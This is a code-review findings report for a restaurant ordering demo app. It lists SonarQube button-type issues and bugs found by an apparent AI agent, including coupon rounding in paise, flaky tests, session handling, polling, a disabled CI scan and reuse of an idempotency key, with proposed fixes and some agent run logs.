- **Status:** Fixed in PR #12, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/owner/menu/page.tsx:176`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-8203a9236cdd`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQFuEQoGrBCTx54

```tsx
    173 |         <button type="button" className="btn" onClick={onCancel}>
    174 |           Cancel
    175 |         </button>
>   176 |         <button className="btn btn-primary" disabled={busy}>
>   177 |           Save dish
>   178 |         </button>
    179 |       </div>
    180 |     </form>
    181 |   );
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 22. Add an explicit "type" attribute to this button.

- **Status:** Fixed in PR #13, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/owner/page.tsx:121`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-b373c96e56d4`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQGuEQoGrBCTx55

```tsx
    118 |         <TextField label="Delivery time (minutes)" name="deliveryMinutes" type="number" min={5} max={180} defaultValue={restaurant.deliveryMinutes} error={error?.fields.deliveryMinutes} />
    119 |         <div className="grid gap-3 sm:col-span-3">
    120 |           <FormError error={error} />
>   121 |           <button className="btn btn-primary justify-self-start" disabled={busy}>
>   122 |             Save settings
>   123 |           </button>
    124 |         </div>
    125 |       </form>
    126 |     </section>
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 23. Add an explicit "type" attribute to this button.

- **Status:** The fix failed: Tirion exited with code 1: ss needs a posture stated up front — a bare `--allow-network` or `[permissions] unattended_network_consent` for any command, or, for a command that names its host, `--allow-network=<host>`, an `allow = ["Net(<host>)"]` rule or the shell sandbox `egress_allowed_host_patterns` setting; the permission was applied tool: shell, npm ci --prefix frontend --no-audit --no-fund && npm run typecheck --prefix frontend tool: shell, npm ci --prefix frontend --no-audit --no-fund && npm run typecheck --prefix frontend, denied: the up-front headless network posture did not permit this request; this command names no host, so only a bare `--allow-network` or `[permissions] unattended_network_consent = "allow"` stated before the run covers it, if this egress is intended; capability=network target=npm ci --prefix frontend --no-audit --no-fund && npm run typecheck --prefix frontend risk=high tool: shell, git status --short; git diff tirion: Waiting for the memory pass to end; ctrl+c stops waiting and closes the session tirion: incomplete after 59s, 14 tool calls, 3 incomplete, 3 files, claude-opus-5-5, 235,241 input and 3,885 output tokens, $0.29, session sess_3f0f55059b7dde7b warning: stopped early because the model did not produce a usable result after retrying. Completion recovery stopped: the check still fails after one request, with no file changed since. The check `shell: npm run typecheck --prefix frontend` still fails, continue it in the session with `tirion --resume sess_3f0f55059b7dde7b`
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/components/address-form.tsx:50`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-d8f0c1223f9f`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQLuEQoGrBCTx5-

```tsx
     47 |             Cancel
     48 |           </button>
     49 |         )}
>    50 |         <button className="btn btn-primary" disabled={busy}>
>    51 |           Save address
>    52 |         </button>
     53 |       </div>
     54 |     </form>
     55 |   );
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 24. Add an explicit "type" attribute to this button.

- **Status:** Fixed in PR #14, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/components/auth-form.tsx:56`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-ac580cb6df95`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQMuEQoGrBCTx5_

```tsx
     53 |           error={error?.fields.password}
     54 |         />
     55 |         <FormError error={error} />
>    56 |         <button className="btn btn-primary" disabled={busy}>
>    57 |           {registering ? 'Create account' : 'Sign in'}
>    58 |         </button>
     59 |       </form>
     60 |     </div>
     61 |   );
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 25. Add an explicit "type" attribute to this button.

- **Status:** The fix failed: Tirion timed out: ielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2399s for 1 background task to report (#5 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2369s for 1 background task to report (#5 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2339s for 1 background task to report (#5 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2309s for 1 background task to report (#5 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2279s for 1 background task to report (#5 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session warning: --timeout elapsed; cancelling the run and finalizing the session tirion: cancelled after 30m 00s, 7 tool calls, 2 incomplete, 2 files, claude-haiku-5-5, 149,846 input and 2,252 output tokens, $0.12, session sess_020da5643bd66acb error: interrupted by termination signal (SIGTERM) next: continue it in the session with `tirion --resume sess_020da5643bd66acb`
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/components/discover.tsx:69`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-495b28825322`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQNuEQoGrBCTx6A

```tsx
     66 |             defaultValue={value('search')}
     67 |             className="field border-ink"
     68 |           />
>    69 |           <button className="btn btn-primary">Search</button>
     70 |         </form>
     71 |       </section>
     72 | 
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 26. Percentage coupons are rounded to whole rupees instead of paise

- **Status:** Being fixed
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/services/pricing.ts:29`
- **Found by:** Tirion
- **Finding:** `code-bug-c25c6e2a52a6`

```ts
     26 | 
     27 | export const rupees = (paise: number) => `₹${(paise / 100).toLocaleString('en-IN', { maximumFractionDigits: 2 })}`;
     28 | 
>    29 | const percentOf = (paise: number, percent: number) => Math.round((paise / 100) * (percent / 100)) * 100;
     30 | 
     31 | function cartSubtotal(lines: Quote['lines']): number {
     32 |   let sum = 0;
```

#### What's wrong

All amounts in the app are whole paise (1 rupee = 100 paise). The percentage helper converts to rupees, rounds there, and converts back:

```ts
const percentOf = (paise, percent) => Math.round((paise / 100) * (percent / 100)) * 100;
```

The discount is therefore always a multiple of ₹1, which can be up to 50 paise away from the real percentage. Tax is calculated on the discounted subtotal, so it is slightly wrong too.

#### When it happens

At Dosa Darbar, order one Masala Dosa (₹95) and one Ghee Roast Dosa (₹120) with coupon `SAVE10`. The subtotal is 21500 paise, so 10% is 2150 paise (₹21.50). The code computes `Math.round(21.5) * 100 = 2200` and takes ₹22 off.

This happens whenever the percentage is not a whole number of rupees. It also makes `backend/test/pricing.test.ts` fail at random, because that test uses random quantities and expects the exact share.

#### Why it matters

Customers are charged the wrong total and wrong tax on many orders with a percentage coupon (`SAVE10`, or `TASTY50` below its cap). The error is up to 50 paise of discount per order, in either direction. The wrong amounts are stored with the order.

#### How to fix it

Round in paise:

```ts
const percentOf = (paise: number, percent: number) => Math.round((paise * percent) / 100);
```

### 27. Coupon test uses random quantities and fails about half the time

- **Status:** Waiting for another fix
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/test/pricing.test.ts:13`
- **Found by:** Tirion
- **Finding:** `code-bug-073c9f52381d`

```ts
     10 | });
     11 | after(() => app.stop());
     12 | 
>    13 | const randomQuantity = () => 1 + Math.floor(Math.random() * 6);
     14 | 
     15 | test('a percentage coupon takes the exact share off any cart', () => {
     16 |   const [masalaDosa, gheeRoast] = getMenu(app.db, 1);
```

#### What's wrong

The test picks both item quantities with `1 + Math.floor(Math.random() * 6)`, so each run checks a different cart. The result depends on which quantities come up:

- The dishes cost ₹95 and ₹120, so the 10% discount should be `9.5 × a + 12 × b` rupees, where `a` and `b` are the quantities.
- The test expects that discount exact to the paisa.
- `percentOf` in `backend/src/services/pricing.ts` rounds the discount to a whole rupee: `Math.round((paise / 100) * (percent / 100)) * 100`.
- When `a` is even, the exact discount is already a whole rupee and the test passes. When `a` is odd, it ends in 50 paise and the test fails.

The rounding in `percentOf` is a real defect, but the random input means the test reports it only on some runs.

#### When it happens

Run `npm test` several times without changing any code. With `a = 1, b = 1` the subtotal is 21500 paise, the test expects a discount of 2150 and the code returns 2200, so it fails. With `a = 2, b = 1` the subtotal is 31000, both values are 3100, and it passes. `a` is odd in 3 of its 6 possible values, so about 50% of runs fail.

#### Why it matters

CI passes or fails at random on identical code. Unrelated changes get blocked, and a re-run can turn the build green while the pricing defect is still there. Developers learn to ignore the failure.

#### How to fix it

Use fixed quantities, or loop over all of them, so the result is the same every time:

```ts
for (let a = 1; a <= 6; a++) {
  for (let b = 1; b <= 6; b++) {
    const items = [
      { menuItemId: masalaDosa!.id, quantity: a },
      { menuItemId: gheeRoast!.id, quantity: b },
    ];
    const quote = buildQuote(app.db, { restaurantId: 1, items, coupon: 'SAVE10' });
    assert.equal(quote.discount, Math.round((quote.subtotal * 10) / 100), `subtotal ${quote.subtotal}`);
  }
}
```

The test will then fail every time until `percentOf` is also fixed to round to the paisa, for example `Math.round((paise * percent) / 100)`.

### 28. Any failure of `/auth/me` is treated as being signed out

- **Status:** Fixed in PR #24, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/lib/session.tsx:27`
- **Found by:** Tirion
- **Finding:** `code-bug-056a418fb311`

```tsx
     24 |   useEffect(() => {
     25 |     const expire = () => setUser(null);
     26 |     window.addEventListener(SESSION_EXPIRED, expire);
>    27 |     api<{ user: User }>('/auth/me').then((data) => setUser(data.user), expire);
     28 |     return () => window.removeEventListener(SESSION_EXPIRED, expire);
     29 |   }, []);
     30 | 
```

#### What's wrong

When the app loads, `SessionProvider` calls `/auth/me` to find out who is signed in. The same `expire` function handles every rejection:

```ts
api<{ user: User }>('/auth/me').then((data) => setUser(data.user), expire);
```

`expire` sets `user` to `null`, which means "signed out". However, `api()` also rejects for network failures, for a proxy error while the API is down, and for HTTP 500 responses. None of these mean that the session has ended.

The request is never retried, so the wrong state lasts until the page is reloaded or the user signs in again.

#### When it happens

A signed-in owner reloads `/owner/orders` while the API is restarting or the connection drops briefly. `/auth/me` fails with `UNREACHABLE`, `user` becomes `null`, and `RequireRole` redirects to `/login?next=/owner/orders`. The session cookie is still valid, but the owner sees a sign-in form with no explanation.

#### Why it matters

Customers and owners with valid sessions appear to be signed out after any brief outage. They are taken off the page they were using and asked for their password again. At checkout, a signed-in customer sees "Sign in to order" and cannot place the order.

#### How to fix it

Set `user` to `null` only when the server says the user is not authenticated. For other errors, retry or expose an error state.

```ts
const load = () =>
  api<{ user: User }>('/auth/me').then(
    (data) => setUser(data.user),
    (error) => {
      if (toApiError(error).status === 401) setUser(null);
      else retryTimer = setTimeout(load, 3000); // clear this on unmount
    },
  );
```

### 29. Polling discards every response when requests take longer than 4 seconds

- **Status:** Waiting for another fix
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/lib/api.ts:85`
- **Found by:** Tirion
- **Finding:** `code-bug-c2630a187858`

```ts
     82 |   useEffect(() => {
     83 |     void reload();
     84 |     const timer = setInterval(() => {
>    85 |       if (shouldPoll.current && !document.hidden) void reload();
     86 |     }, 4000);
     87 |     return () => {
     88 |       latestRequest.current++;
```

#### What's wrong

`useApi` refreshes live pages with a fixed `setInterval` of 4 seconds. Each tick calls `reload()` without checking whether the previous request has finished.

`reload()` increments `latestRequest.current` and applies a result only if its own number is still the latest. If a response takes more than 4 seconds, the next tick has already increased the number by the time it arrives, so the response is thrown away. The same happens to the next one, and so on.

Errors go through the same check, so a slow failure is discarded too and the page never shows its "Live updates paused" message.

#### When it happens

An owner has `/owner/orders` open on a slow connection, or the API is under load, and each response takes about 5 seconds. The first load works because polling starts only once data exists. After that, requests start at 4s, 8s, 12s and so on, and each is superseded before its response arrives. The list stays frozen while this continues.

#### Why it matters

Owners do not see new orders, and customers do not see status changes. Nothing on screen says the data is out of date. Overlapping requests also pile up and add load to a server that is already slow.

#### How to fix it

Do not start a poll while another request is in flight. For example, track it with a ref:

```ts
const polling = useRef(false);

const timer = setInterval(async () => {
  if (polling.current || !shouldPoll.current || document.hidden) return;
  polling.current = true;
  try {
    await reload();
  } finally {
    polling.current = false;
  }
}, 4000);
```

Alternatively, schedule the next poll with `setTimeout` after the previous one settles. Adding a fetch timeout with `AbortSignal.timeout(...)` stops a hung request from blocking polling forever.

### 30. The SonarQube scan step is commented out, so the workflow never analyses any code

- **Status:** New, not triaged yet
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `.github/workflows/sonar.yml:38`
- **Found by:** Tirion
- **Finding:** `code-bug-5f0653d59f16`

```yml
     35 |           "backend/test/**/*.test.ts"
     36 | 
     37 |       # A failed test still fails the job, but the code is analysed either way.
>    38 |       #- name: Scan
     39 |       #  if: ${{ !cancelled() && steps.install.outcome == 'success' }}
     40 |       #  uses: SonarSource/sonarqube-scan-action@v9
     41 |       #  env:
```

#### What's wrong

The workflow is named `SonarQube Cloud` and its only job is called `scan`. The one step that runs the analysis (`SonarSource/sonarqube-scan-action`) is commented out on lines 38-42.

1. The job checks out the full git history, installs the backend and runs the tests.
2. The tests write a coverage report to `coverage/lcov.info`, which `sonar-project.properties` is configured to read.
3. The job then ends. Nothing sends the source or the coverage report to SonarQube Cloud, and the report is discarded with the runner.

The comment on line 37 still says "the code is analysed either way", which is no longer true. No other workflow in the repository runs the scan.

#### When it happens

Open a pull request, or push to `main`, with a change that SonarQube would flag but that doesn't break the backend tests, such as an injection flaw in `backend/src` or any problem in `frontend/src`. The `scan` job passes with a green check, although no analysis ran.

#### Why it matters

Maintainers and reviewers see a passing check named after SonarQube and can reasonably assume the code was scanned. This workflow submits no code, coverage or quality gate data, so vulnerabilities and bugs can be merged unnoticed. The frontend is hit hardest, because this workflow does not check it in any other way.

#### How to fix it

Restore the step, aligned with the other steps:

```yaml
      # A failed test still fails the job, but the code is analysed either way.
      - name: Scan
        if: ${{ !cancelled() && steps.install.outcome == 'success' }}
        uses: SonarSource/sonarqube-scan-action@<full-commit-sha> # v9
        env:
          SONAR_TOKEN: ${{ secrets.SONAR_TOKEN }}
```

Before enabling it:

- Add the `SONAR_TOKEN` repository secret.
- Replace the `<ORG>` and `<PROJECT_KEY>` placeholders in `sonar-project.properties`, or the scan will fail.
- Skip the step for pull requests from forks, which don't receive the secret.

If the scan is disabled on purpose, rename the workflow and job to something like `Backend tests` so the green check isn't misleading.

### 31. Delivery test is flaky because it allows only 5 ms of real-time delay

- **Status:** Fixed in PR #20, waiting for the quality gate
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `backend/test/delivery.test.ts:23`
- **Found by:** Tirion
- **Finding:** `code-bug-8ae3e1b5bf12`

```ts
     20 |   const readyAt = Date.now();
     21 |   while (getOrder(app.db, config, scope, order.id).status === 'ready') await sleep(5);
     22 |   const late = Date.now() - readyAt - config.pickupDelayMs;
>    23 |   assert.ok(late <= 5, `left ${late} ms late`);
     24 | });
     25 | 
```

#### What's wrong

The test uses the real clock. It marks an order ready with a 40 ms pickup delay, then polls in a loop with `sleep(5)` until the status changes. It then requires the change to be seen within 5 ms of the due time:

```ts
while (getOrder(...).status === 'ready') await sleep(5);
const late = Date.now() - readyAt - config.pickupDelayMs;
assert.ok(late <= 5, `left ${late} ms late`);
```

`sleep(5)` guarantees only a minimum wait. One poll interval already uses up the whole allowance, before counting timer delay, the database queries and the write that moves the order on. The test therefore measures how busy the machine is, not whether the code is right.

#### When it happens

Run the test on a loaded CI runner, alongside the other test files that Node runs in parallel, or on Windows, where timers usually tick about every 15 ms. If a poll lands just before the 40 ms mark and the next one finishes more than 5 ms after it, the test fails with, for example, `left 9 ms late`, although the delivery code is correct.

#### Why it matters

The test suite and the CI job fail at random. Developers lose time on reruns and may start to ignore real failures.

#### How to fix it

Use a controlled clock instead of real time, so the result is always the same:

```ts
let now = Date.now();
const config = { ...app.config, now: () => now, pickupDelayMs: 40 };
// ...mark the order ready...
now += 39;
assert.equal(getOrder(app.db, config, scope, order.id).status, 'ready');
now += 1;
assert.equal(getOrder(app.db, config, scope, order.id).status, 'out_for_delivery');
```

### 32. Checkout reuses one idempotency key after the cart changes, so an edited order is silently dropped

- **Status:** Waiting for another fix
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `frontend/src/app/checkout/page.tsx:71`
- **Found by:** Tirion
- **Finding:** `code-bug-47468c46db8f`

```tsx
     68 |   const [coupon, setCoupon] = useState('');
     69 |   const [payment, setPayment] = useState('cod');
     70 |   const [notes, setNotes] = useState('');
>    71 |   const [orderKey] = useState(newKey); // stops a repeated submission creating a second order
     72 |   const { busy, error, run } = useSubmit();
     73 | 
     74 |   const deliverable = addresses.data?.items.filter((address) => address.city === cart.restaurant.city) ?? [];
```

#### What's wrong

`const [orderKey] = useState(newKey)` creates one idempotency key when the checkout opens and never changes it. The key is meant to stop the same submission creating two orders, but it is also sent after the customer changes the cart, address, coupon, payment method or notes.

On the server, `placeOrder` first looks for an order with the same user and key. If it finds one, it returns that order straight away and doesn't compare its contents with the new request.

If the first attempt was saved but its response was lost, the next attempt gets the old order back, even when it asks for something different. The page treats that as success: it clears the cart and opens the old order.

#### When it happens

1. A customer clicks **Place order** for 1 dosa. The server saves the order, but the connection drops before the response arrives.
2. The page shows "We can't reach the server. Check your connection and try again." and keeps the cart.
3. The customer changes the quantity to 3, or picks another address, and clicks **Place order** again.
4. The server finds the old key and returns the first order for 1 dosa to the original address. The page clears the cart and opens that order with no warning.

#### Why it matters

The customer believes the updated order went through, but the restaurant prepares the original one, possibly for the wrong address. Their changes are lost with the cart. It only happens when a response is lost after the order is saved, such as on a poor mobile connection.

#### How to fix it

Don't treat a changed order as a repeat of the old one. Simply making a new key for each change would risk a second order, because the first may already exist. The safer fix is to have the server store a hash of the request with the key and refuse a mismatch:

```ts
if (existing) {
  if (existing.request_hash !== hash(input)) {
    throw conflict('ORDER_ALREADY_PLACED', 'Your earlier order went through. Check your orders before placing another.');
  }
  return { id: existing.id, created: false };
}
```

